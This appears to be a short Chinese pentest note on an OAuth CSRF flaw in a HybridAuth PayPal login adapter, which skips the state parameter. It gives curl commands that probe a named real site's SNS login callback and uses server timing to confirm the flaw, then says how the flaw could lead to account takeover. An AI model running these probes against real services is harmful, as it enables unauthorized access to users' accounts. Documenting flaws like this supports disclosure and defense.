## 原理
HybridAuth 等 SNS 登录在 start 时把 `hauth.start`/nonce 写入会话，回调时校验 `state=<nonce>:mode`。部分适配器（如 PayPal）实现里根本不在授权 URL 追加 state，回调时也不校验，形成 OAuth CSRF：攻击者用自己的 IdP 授权码让受害者浏览器完成一次 SNS 回调。

## 实测命令（curl，带同一 cookie jar）
```bash
UA='Mozilla/5.0 ... Chrome/125.0 Safari/537.36'
# 1. start
curl -sS -D - -o /dev/null -A "$UA" -c jar 'https://account.offgamers.com/sso/sns/request?ha_provider=PayPal'
# 2. 取 IdP 授权 URL（观察是否含 state）
curl -sS -D - -o /dev/null -A "$UA" -b jar -c jar 'https://account.offgamers.com/sso/sns/response?hauth.start=PayPal&hauth.time=<ts>'
# 3. 无 state 回调 + 计时
curl -sS -D - -o /dev/null -A "$UA" -b jar 'https://account.offgamers.com/sso/sns/response/PayPal?code=fakecode001'
```
判据：Location 回到 `/sso/sns/request?ha_provider=PayPal` 且 `server-timing: origin; dur` 远大于无 code 对照（实测 887ms vs 49ms）= 已出站交换、state 被忽略。

## 结论边界
取得真实 IdP 授权码后仍需确认落地语义（登录 vs 绑定）。登录 CSRF 可让受害者登入攻击者账号；绑定 CSRF 才能接管受害者账号。